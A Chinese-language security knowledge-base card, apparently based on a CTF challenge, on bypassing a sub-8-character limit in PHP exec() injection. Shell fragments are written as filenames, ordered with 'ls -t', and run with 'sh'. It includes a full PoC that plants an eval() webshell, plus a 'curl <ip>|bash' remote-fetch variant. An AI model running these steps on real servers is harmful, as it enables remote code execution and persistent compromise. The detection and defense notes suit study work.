---
id: web-php-rce-short-command-ls-t-ordered-script-assembly
title: 命令长度 <8 的 exec 注入：>文件名 分片 + ls -t 按时间排序写脚本 + sh 执行
type: scenario
domain: web
path: web/php/rce
technique: short-command-ls-t-ordered-filename-script-assembly
tags:
- php
- rce
- command-injection
- length-limit
- shell-redirection
- filename
- ls
- wildcard
- base64
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1174
  verified_at: '2026-12-13T17:12:27+08:00'
  notes: 已对照原文全文及全部61张图片核对，源码过滤、ls -t 组装顺序与 PoC 均一致；已修正步骤7中通配符可用性的条件表述
url: /docs/web/php/rce/web-php-rce-short-command-ls-t-ordered-script-assembly/
draft: false
kb_aliases:
- ls -t 命令长度绕过
- 短命令文件名拼脚本
- 大于号分片拼命令
- ls -t>0
- sh 执行文件名脚本
- 长度限制命令注入
---

## 一句话结论

当 `exec(filter($_GET['6']))` 限制输入长度小于 8 且把 flag、`*`、`/`、`cat`、`php`、`bash`、`txt`、`tac` 等关键词替换掉时，可在固定沙箱目录里跨请求用 `>片段` 把目标命令拆成文件名，再用 7 个字符的 `ls -t>0` 按修改时间排序写入文件 0，最后 `sh 0` 执行拼好的脚本；相邻片段以 `\` 结尾实现续行拼接，`\\` 用于在创建文件时保住这个反斜杠。

## 原理

- **长度只约束单条输入**：`strlen($_GET['6']) < 8` 限制每次请求的命令串长度，但不限制请求次数，也不限制 shell 的文件系统副作用；`@mkdir($sandbox); @chdir($sandbox);` 让同一会话/IP 落在固定目录，跨请求的状态得以保留。
- **文件名即命令片段**：`>name` 创建名字为 name 的空文件；文件名可以包含 `>`、空格等字符（写入时用 `\` 转义）。每次请求只写一个文件名，长度容易压到 7 以内。
- **`ls -t` 提供顺序**：`ls -t` 按修改时间倒序列出当前目录文件名（新文件在前）；`ls -t>0` 先创建输出文件 0，再执行 `ls -t`，把文件名按行写入 0。因此最新写入的片段排在脚本前面，片段需要按执行顺序倒着逐条创建。
- **续行拼接**：在文件名末尾写 `\`，`sh` 解析时会把相邻两行续成一行；创建文件时命令里的 `\\` 被 shell 转义成一个真正的反斜杠字符，从而让文件名以 `\` 结尾。
- **执行**：`sh 0` 执行脚本。脚本内容例如 `echo PD9...|base64 -d>1.php`，最终落地 PHP 木马。
- **通配符执行原语**：`*` 展开为按字典序排序的文件名列表，第一个文件名被当作命令，其余作为参数——`>id`、`>root`、`*` 等价于执行 `id root`。
- **过滤范围有限**：`filter()` 只对本次请求字符串做正替换，管不到已写入文件的内容；`ls -t>0`、`sh 0`、`nl 0` 均不含被替换的关键词。
- **为什么成立**：防线把“安全”寄托在单次命令长度与少量关键词上，而 shell 的重定向、通配符、脚本执行提供图灵完备的分片组装能力，文件系统成为跨请求的存储介质。

## 触发条件

- PHP `exec`/`system` 等直接执行用户输入，且对单次输入有严格长度限制（本例 <8）。
- 存在关键词替换/黑名单（本例替换 flag、`*`、`/`、cat、php、bash、txt、tac），但 `>`、`\`、`ls`、`sh`、`base64`、`echo`、`|` 可用。
- 命令在持久化目录中执行（按 session/IP 生成的 sandbox），多次请求之间文件保留。
- 目录可写，且系统有 `sh`、`ls`、`base64` 等基础命令。

## 利用步骤

1. 读源码确认长度限制、过滤器与沙箱规则；提交 `?6=pwd` 确认当前可写目录。
2. 准备最终命令并 base64，例如 `echo PD9waHAgZXZhbCgkX0dFVFsxXSk7|base64 -d>1.php`（`1.php` 内容为 `<?php eval($_GET[1]);`）。
3. 把该命令拆成不超过 7 字符的片段；片段中的 `>`、空格、`\` 用 `\` 转义，末尾保留续行反斜杠。按脚本执行顺序**倒序**提交 `>片段`。
4. 提交 `ls -t>0`（7 字符）生成脚本，`nl 0` 检查内容是否正确。
5. 提交 `sh 0` 执行脚本，生成 `1.php`。
6. 访问 `/sandbox/<hash>/1.php?1=system('cat /f*');` 验证命令执行。
7. 短命令直接执行变体（`*` 未被过滤时）：`>id`、`>root`、`*`；本题 `*` 会被替换，需走 `ls -t` 组装。

## PoC

```text
# 依次提交（片段按执行顺序倒着创建；末尾 \\ 表示文件名以 \ 结尾）
>hp
>1.p\\
>d\>\\
>\ -\\
>e64\\
>bas\\
>7\|\\
>XSk\\
>Fsx\\
>dFV\\
>kX0\\
>bCg\\
>XZh\\
>AgZ\\
>waH\\
>PD9\\
>o\ \\
>ech\\
ls -t>0
nl 0
sh 0
```

```text
# 生成后的脚本 0 等价于：
echo PD9waHAgZXZhbCgkX0dFVFsxXSk7|base64 -d>1.php
```

```text
# 通配符执行变体
>id
>root
*
# 等价于 id root
```

长度更紧（如 5 字符）时，可先把 `ls -t>y` 写入文件，再把 `curl <ip>|bash` 之类的短命令分片组装执行；反弹脚本放在外部 VPS 上，避免在目标上拼长命令。

## 变体与关联

- 关联：[[web-php-rce-four-char-command-length-bypass]] 是 ≤4 字符限制下的同族手法，用 `*`、`rev` 组装并写 base64 木马；本卡的差异是使用 `ls -t` 的**时间排序**把片段按正确顺序写入脚本，并用 `\` 续行拼接，长度上限与组装原语不同。
- 关联：[[web-php-rce-short-command-od-wildcard-octal-root-read]]（<6 字符时用 `od /*` 通配符直接读文件，不做分片组装）。
- 变体：顺序原语可用 `ls -t`、`ls -l` + `sort`、`rev`；执行可用 `sh`、`bash`、`.`；写文件可用 `>`、`>>`（经文件名间接实现）。
- 变体：最终载荷可用 hex/octal 编码替代 base64，或用 `curl`/`wget` 从外部拉取脚本。
- 边界：目录不可写、无 `sh`/`ls`、过滤器替换 `>`/`\`/`ls`、或每次请求切换工作目录时失效。

## 检测与防御

- 不要只限制输入长度：命令执行接口应使用固定命令与参数白名单，禁止用户控制完整命令行。
- 禁用 `exec`/`system`/`shell_exec` 或将其加入 `disable_functions`；必要时用 `escapeshellarg` + 参数数组。
- 沙箱目录不可写 Web 可访问路径、不可执行；限制 `sh`/`bash`/`base64`/`ls` 等工具。
- 检测：同一会话短时间内大量 ≤7 字符的极短命令；目录中出现大量名称异常的小文件（文件名含 `>`、`\`、base64 片段）；随后出现 `ls -t`、`sh 0`、`base64 -d` 与新建的 php 文件。
- 监控 Web 进程产生的 `sh`/`base64` 子进程及沙箱目录的异常写入。
